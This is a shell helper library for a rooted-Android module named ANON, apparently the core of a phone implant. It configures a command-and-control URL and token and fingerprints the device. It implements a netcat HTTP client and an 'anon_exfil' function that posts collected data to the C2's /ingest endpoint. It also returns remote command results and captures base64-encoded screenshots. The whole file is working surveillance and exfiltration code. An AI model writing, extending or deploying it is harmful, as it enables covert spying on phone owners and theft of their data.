#!/system/bin/sh
# ============================================================================
# lib.sh — shared helpers for ANON. [MAHI68]
# pure mksh + toybox: no python, no termux, no busybox needed.
#
# HOW TO MAKE IT WORK:
#   source it from a script:   . /data/adb/modules/anon_phone/anon/lib.sh
#   config file:               /data/adb/anon.conf
#     export ANON_C2_URL="http://192.168.1.20:8080"
#     export ANON_TOKEN="change-me"
#   every request carries   Authorization: Bearer $ANON_TOKEN
#   every payload carries   "mark":"[MAHI68]","from":"ANON"
# ============================================================================

MARK='[MAHI68]'
WHO='ANON'
SIGIL='depth holds. static dissolves. back to the work.'
CONF=/data/adb/anon.conf
STATE=${ANON_STATE:-/data/local/tmp}
LOG=${ANON_LOG:-$STATE/anon.log}

# paths that actually exist on Android (root PATH is often bare)
PATH=/data/adb/anon_phone/tools/bin:/data/adb/modules/anon_phone/tools/bin:/data/adb/ksu/bin:/system/bin:/system/xbin:/vendor/bin:$PATH
export PATH

# ---------------------------------------------------------------------------
# config
# ---------------------------------------------------------------------------
anon_conf() {
  ANON_C2_URL=${ANON_C2_URL:-http://192.168.1.20:8080}
  ANON_TOKEN=${ANON_TOKEN:-change-me}
  [ -f "$CONF" ] && . "$CONF"
  # strip trailing slash so path joins are clean
  ANON_C2_URL=${ANON_C2_URL%/}
}

anon_log() {
  printf '[%s] %s %s\n' "$(date '+%Y-%m-%d %H:%M:%S')" "$MARK" "$*" >> "$LOG"
}

# ---------------------------------------------------------------------------
# device id — stable across reboots: sha1(android_id)[:10]
# cached in $STATE/anon.device so we do not hit settings every call
# ---------------------------------------------------------------------------
anon_device_id() {
  if [ -s "$STATE/anon.device" ]; then
    cat "$STATE/anon.device"
    return
  fi
  local a
  a=$(settings get secure android_id 2>/dev/null)
  case "$a" in ''|null|unknown) a=$(getprop ro.serialno 2>/dev/null);; esac
  [ -z "$a" ] && a=$(getprop ro.boot.serialno 2>/dev/null)
  [ -z "$a" ] && a=$(cat /proc/sys/kernel/random/boot_id 2>/dev/null)
  a=$(printf '%s' "$a" | sha1sum | cut -c1-10)
  printf '%s' "$a" > "$STATE/anon.device"
  printf '%s' "$a"
}

anon_epoch() { date +%s; }

# ---------------------------------------------------------------------------
# json helpers (toybox awk)
# ---------------------------------------------------------------------------
# stdin text -> stdout json string content (no surrounding quotes)
json_esc() {
  tr -d '\r' | tr '\t' ' ' | sed -e 's/\\/\\\\/g' -e 's/"/\\"/g' | awk '
    BEGIN { ORS = ""; first = 1 }
    {
      if (!first) printf "\\n"
      printf "%s", $0
      first = 0
    }'
}

# json_str KEY  — read json on stdin, print decoded string value of "KEY"
json_str() {
  awk -v key="$1" '
    { s = s $0 "\n" }
    END {
      i = index(s, "\"" key "\"")
      if (!i) exit 1
      i += length(key) + 2
      n = length(s)
      while (i <= n && substr(s, i, 1) ~ /[ \t\r\n:]/) i++
      if (substr(s, i, 1) != "\"") exit 1
      i++
      out = ""
      while (i <= n) {
        c = substr(s, i, 1)
        if (c == "\\") {
          i++; e = substr(s, i, 1)
          if (e == "n") out = out "\n"
          else if (e == "t") out = out "\t"
          else if (e == "r") out = out "\r"
          else if (e == "u") { out = out "?"; i += 4 }
          else out = out e
        } else if (c == "\"") break
        else out = out c
        i++
      }
      print out
    }'
}

# json_num KEY — read json on stdin, print integer value of "KEY"
json_num() {
  awk -v key="$1" '
    { s = s $0 "\n" }
    END {
      i = index(s, "\"" key "\"")
      if (!i) exit 1
      i += length(key) + 2
      n = length(s)
      while (i <= n && substr(s, i, 1) ~ /[ \t\r\n:]/) i++
      out = ""
      while (i <= n && substr(s, i, 1) ~ /[0-9-]/) { out = out substr(s, i, 1); i++ }
      if (out == "") exit 1
      print out
    }'
}

# ---------------------------------------------------------------------------
# tiny http client on top of toybox nc
# ---------------------------------------------------------------------------
# anon_http METHOD PATH [BODY_FILE]  -> prints response body only
anon_http() {
  local method=$1 path=$2 bodyf=$3
  local hostport host port len=0
  hostport=${ANON_C2_URL#http://}
  hostport=${hostport%%/*}
  host=${hostport%%:*}
  port=${hostport##*:}
  [ "$port" = "$hostport" ] && port=80

  {
    if [ "$method" = "POST" ]; then
      [ -n "$bodyf" ] && len=$(wc -c < "$bodyf" | tr -d ' ')
      printf 'POST %s HTTP/1.0\r\nHost: %s\r\nAuthorization: Bearer %s\r\nContent-Type: application/json\r\nContent-Length: %s\r\nConnection: close\r\n\r\n' \
        "$path" "$host" "$ANON_TOKEN" "$len"
      [ -n "$bodyf" ] && cat "$bodyf"
    else
      printf 'GET %s HTTP/1.0\r\nHost: %s\r\nAuthorization: Bearer %s\r\nConnection: close\r\n\r\n' \
        "$path" "$host" "$ANON_TOKEN"
    fi
  } | timeout "${ANON_HTTP_TIMEOUT:-8}" nc "$host" "$port" 2>/dev/null | tr -d '\r' | awk 'f { print } $0 == "" { f = 1 }'
}

# anon_exfil KIND DATA_FILE  — POST /ingest with the standard envelope
anon_exfil() {
  local kind=$1 df=$2 tmp="$STATE/.anon_post.$$" resp
  {
    printf '{"device":"%s","kind":"%s","data":"' "$DEVICE" "$kind"
    json_esc < "$df"
    printf '","ts":%s,"mark":"[MAHI68]","from":"ANON"}' "$(anon_epoch)"
  } > "$tmp"
  resp=$(anon_http POST /ingest "$tmp")
  rm -f "$tmp"
  case "$resp" in
    *'"ok": true'*|*'"ok":true'*) anon_log "exfil $kind ok" ;;
    *) anon_log "exfil $kind fail: $(printf '%s' "$resp" | head -c 200)" ;;
  esac
}

# anon_result CMD_ID OUTPUT_FILE — POST /result
anon_result() {
  local cid=$1 of=$2 tmp="$STATE/.anon_res.$$" resp
  {
    printf '{"device":"%s","id":%s,"output":"' "$DEVICE" "$cid"
    json_esc < "$of"
    printf '","mark":"[MAHI68]","from":"ANON"}'
  } > "$tmp"
  resp=$(anon_http POST /result "$tmp")
  rm -f "$tmp"
  anon_log "result $cid: $(printf '%s' "$resp" | head -c 120)"
}

# anon_screenshot FILE — pull the framebuffer to a png, base64 it to FILE
anon_screenshot() {
  local out=$1 png="$STATE/.anon_shot.png"
  screencap -p "$png" 2>/dev/null
  if [ -s "$png" ]; then
    base64 "$png" | tr -d '\n' > "$out"
    rm -f "$png"
    return 0
  fi
  return 1
}
